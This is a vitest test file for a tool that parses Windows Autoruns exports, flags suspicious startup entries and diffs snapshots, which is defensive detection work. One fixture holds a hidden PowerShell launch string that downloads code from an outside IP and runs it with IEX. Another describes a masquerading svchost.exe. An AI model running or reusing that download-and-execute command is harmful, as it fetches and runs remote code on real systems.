import { describe, expect, it } from 'vitest';
import { analyzeAutorun, AUTORUN_RULES, diffAutoruns, isFlagged, parseAutoruns, type AutorunEntry } from './autoruns';

const H = 'Time,Entry Location,Entry,Enabled,Category,Profile,Description,Signer,Company,Image Path,Version,Launch String,MD5,SHA-1,PESHA-1,PESHA-256,SHA-256,IMP';
const q = (v: string) => `"${v.replace(/"/g, '""')}"`;
interface R { time?: string; loc?: string; entry?: string; en?: string; cat?: string; desc?: string; signer?: string; company?: string; image?: string; launch?: string; sha256?: string; md5?: string }
const row = (r: R) => [r.time ?? '12/1/2024 3:04 AM', r.loc ?? 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run', r.entry ?? 'App', r.en ?? 'enabled', r.cat ?? 'Logon', 'System-wide', r.desc ?? 'App', r.signer ?? '(Verified) Vendor Inc', r.company ?? 'Vendor Inc', r.image ?? 'c:\\program files\\vendor\\app.exe', '1.0', r.launch ?? '"C:\\Program Files\\Vendor\\app.exe" /bg', r.md5 ?? 'AAAA', '', '', '', r.sha256 ?? 'BBBB', ''].map(q).join(',');
const csv = (...rows: R[]) => [H, ...rows.map(row)].join('\r\n');
const one = (r: R, sig = true) => {
  // a second, verified row makes the export carry signature data, as a real autorunsc -s export does
  const p = parseAutoruns(csv(r, { entry: 'filler' }), 'a.csv');
  return analyzeAutorun(p.entries[0], sig && p.signatureData);
};
const ids = (r: R) => one(r).findings.map((f) => f.rule);

describe('parseAutoruns', () => {
  it('reads the columns, lower-cases hashes and numbers the rows', () => {
    const p = parseAutoruns(csv({ entry: 'One' }, { entry: 'Two', en: 'disabled', md5: 'ABCD', sha256: 'EF01' }), 'a.csv', 10);
    expect(p.notes).toEqual([]);
    expect(p.signatureData).toBe(true);
    expect(p.hashData).toBe(true);
    expect(p.entries.map((e) => [e.id, e.row, e.entry])).toEqual([[10, 1, 'One'], [11, 2, 'Two']]);
    expect(p.entries[1]).toMatchObject({ enabled: false, md5: 'abcd', sha256: 'ef01', category: 'Logon', company: 'Vendor Inc', version: '1.0', location: 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run' });
    expect(p.entries[0].signature).toBe('verified');
  });
  it('reads tab-separated output and ignores a byte-order mark', () => {
    const tsv = '\uFEFFTime\tEntry Location\tEntry\tEnabled\tCategory\tProfile\tDescription\tSigner\tCompany\tImage Path\tVersion\tLaunch String\n12/1/2024\tHKLM\\Run\tX\tenabled\tLogon\tSystem-wide\td\t(Not verified) Unsigned\tc\tc:\\a.exe\t1\tc:\\a.exe\n';
    const p = parseAutoruns(tsv, 'a.tsv');
    expect(p.entries).toHaveLength(1);
    expect(p.entries[0]).toMatchObject({ entry: 'X', signature: 'not-verified', imagePath: 'c:\\a.exe' });
  });
  it('strips "File not found:" from the image path and flags the entry as missing', () => {
    const e = parseAutoruns(csv({ image: 'File not found: C:\\gone\\a.exe' }), 'a.csv').entries[0];
    expect(e.missingFile).toBe(true);
    expect(e.imagePath).toBe('C:\\gone\\a.exe');
  });
  it('skips blank rows and repeated header rows', () => {
    const p = parseAutoruns([H, row({ entry: 'A' }), '', H, row({ entry: 'B' })].join('\n'), 'a.csv');
    expect(p.entries.map((e) => e.entry)).toEqual(['A', 'B']);
  });
  it('turns signature and hash features off with an explanation when the columns carry no data', () => {
    const noSig = 'Time,Entry Location,Entry,Enabled,Category,Profile,Description,Signer,Company,Image Path,Version,Launch String\n12/1/2024,HKLM\\Run,X,enabled,Logon,All,d,,c,c:\\a.exe,1,c:\\a.exe\n';
    const p = parseAutoruns(noSig, 'a.csv');
    expect(p.signatureData).toBe(false);
    expect(p.hashData).toBe(false);
    expect(p.notes.join(' ')).toMatch(/-s/);
    expect(p.notes.join(' ')).toMatch(/-h/);
    expect(analyzeAutorun(p.entries[0], p.signatureData).findings.map((f) => f.rule)).not.toContain('ar.not-verified');
  });
  it('explains an unrecognised file', () => {
    expect(parseAutoruns('a,b\n1,2', 'x').notes.join(' ')).toMatch(/Entry Location/);
    expect(parseAutoruns(H, 'x').notes.join(' ')).toMatch(/no data rows/);
  });
});

describe('rules', () => {
  it('a verified, ordinary vendor entry has no findings', () => {
    expect(one({}).findings).toEqual([]);
  });
  it('flags unverified and unsigned files, but not verified ones', () => {
    expect(ids({ signer: '(Not verified) File is not signed' })).toContain('ar.not-verified');
    expect(ids({ signer: '' })).toContain('ar.not-verified');
    expect(ids({ signer: '(Verified) Vendor Inc' })).not.toContain('ar.not-verified');
  });
  it('flags a Microsoft claim that the signature does not back up', () => {
    expect(ids({ company: 'Microsoft Corporation', signer: '(Not verified) Unsigned' })).toContain('ar.ms-claim-unverified');
    expect(ids({ company: 'Microsoft Corporation', signer: '(Verified) Contoso Ltd' })).toContain('ar.ms-claim-unverified');
    expect(ids({ desc: 'Microsoft Windows Service', company: '', signer: '' })).toContain('ar.ms-claim-unverified');
    expect(ids({ company: 'Microsoft Corporation', signer: '(Verified) Microsoft Windows' })).not.toContain('ar.ms-claim-unverified');
    expect(ids({ company: 'Microsoft Corporation', signer: '(Verified) Microsoft Corporation' })).not.toContain('ar.ms-claim-unverified');
  });
  it('flags uncommon locations that are not Microsoft-signed', () => {
    expect(ids({ cat: 'Winsock Providers' })).toContain('ar.uncommon-location');
    expect(ids({ cat: 'Print Monitors', signer: '(Not verified) x' })).toContain('ar.uncommon-location');
    expect(ids({ cat: 'Winlogon', signer: '(Verified) Microsoft Windows', company: 'Microsoft Corporation' })).not.toContain('ar.uncommon-location');
    expect(ids({ cat: 'Logon' })).not.toContain('ar.uncommon-location');
  });
  it('reports missing files and disabled entries, and does not call a missing file unsigned', () => {
    const f = ids({ image: 'File not found: C:\\gone\\a.exe', signer: '' });
    expect(f).toContain('ar.missing-file');
    expect(f).not.toContain('ar.not-verified');
    expect(ids({ en: 'disabled' })).toContain('ar.disabled');
  });
  it('applies the Windows command and path rules to the launch string and image path', () => {
    const f = ids({ launch: 'powershell.exe -w hidden -nop -c "IEX (New-Object Net.WebClient).DownloadString(\'http://45.33.32.156/a\')"', image: 'c:\\windows\\system32\\windowspowershell\\v1.0\\powershell.exe' });
    expect(f).toEqual(expect.arrayContaining(['win.ps-hidden-window', 'win.ps-download-exec']));
    expect(ids({ image: 'c:\\users\\bob\\appdata\\roaming\\svchost.exe', launch: 'c:\\users\\bob\\appdata\\roaming\\svchost.exe' })).toEqual(expect.arrayContaining(['win.exec-user-writable', 'win.masquerade']));
  });
  it('decodes encoded launch strings', () => {
    const enc = Buffer.from('whoami /priv', 'utf16le').toString('base64');
    expect(one({ launch: `powershell -enc ${enc}` }).decoded[0].text).toBe('whoami /priv');
  });
  it('isFlagged ignores info-only entries', () => {
    expect(isFlagged(one({ en: 'disabled' }))).toBe(false);
    expect(isFlagged(one({ signer: '' }))).toBe(true);
  });
  it('every rule has a why and an innocent explanation', () => {
    for (const r of AUTORUN_RULES) {
      expect(r.why.length).toBeGreaterThan(30);
      expect(r.benign.length).toBeGreaterThan(15);
      expect(r.id).toMatch(/^ar\.[a-z-]+$/);
    }
  });
});

describe('diffAutoruns', () => {
  const E = (r: R): AutorunEntry => parseAutoruns(csv(r), 'a.csv').entries[0];
  it('reports added, removed and changed entries', () => {
    const base = [E({ entry: 'Keep' }), E({ entry: 'Gone' }), E({ entry: 'Patched', sha256: 'AA' }), E({ entry: 'Resigned', signer: '(Verified) A' }), E({ entry: 'Off' })];
    const cur = [E({ entry: 'keep' }), E({ entry: 'New' }), E({ entry: 'Patched', sha256: 'BB', launch: '"C:\\x.exe" /new' }), E({ entry: 'Resigned', signer: '(Not verified) A' }), E({ entry: 'Off', en: 'disabled' })];
    const d = diffAutoruns(base, cur);
    expect(d.map((c) => `${c.kind}:${(c.current ?? c.baseline)?.entry}`)).toEqual(['added:New', 'changed:Off', 'changed:Patched', 'changed:Resigned', 'removed:Gone']);
    expect(d.find((c) => c.current?.entry === 'Patched')?.changes.join(' | ')).toMatch(/SHA-256: aa → bb/);
    expect(d.find((c) => c.current?.entry === 'Patched')?.changes.join(' | ')).toMatch(/Launch string/);
  });
  it('treats a changed image path as one removed and one added entry', () => {
    const d = diffAutoruns([E({ entry: 'A', image: 'c:\\a.exe' })], [E({ entry: 'A', image: 'c:\\b.exe' })]);
    expect(d.map((c) => c.kind)).toEqual(['added', 'removed']);
  });
  it('is empty for identical sets', () => {
    expect(diffAutoruns([E({})], [E({})])).toEqual([]);
  });
});

describe('hostile input', () => {
  it('stays fast on a large export and on pathological cells', () => {
    const big = csv(...Array.from({ length: 20_000 }, (_, i) => ({ entry: `e${i}`, launch: 'x '.repeat(100) })));
    let t = performance.now();
    const p = parseAutoruns(big, 'a.csv');
    for (const e of p.entries.slice(0, 2000)) analyzeAutorun(e, true);
    expect(performance.now() - t).toBeLessThan(5000);
    t = performance.now();
    parseAutoruns(H + '\n' + '"'.repeat(200_000), 'a.csv');
    parseAutoruns(H + '\n' + ','.repeat(200_000), 'a.csv');
    expect(performance.now() - t).toBeLessThan(2000);
  });
});
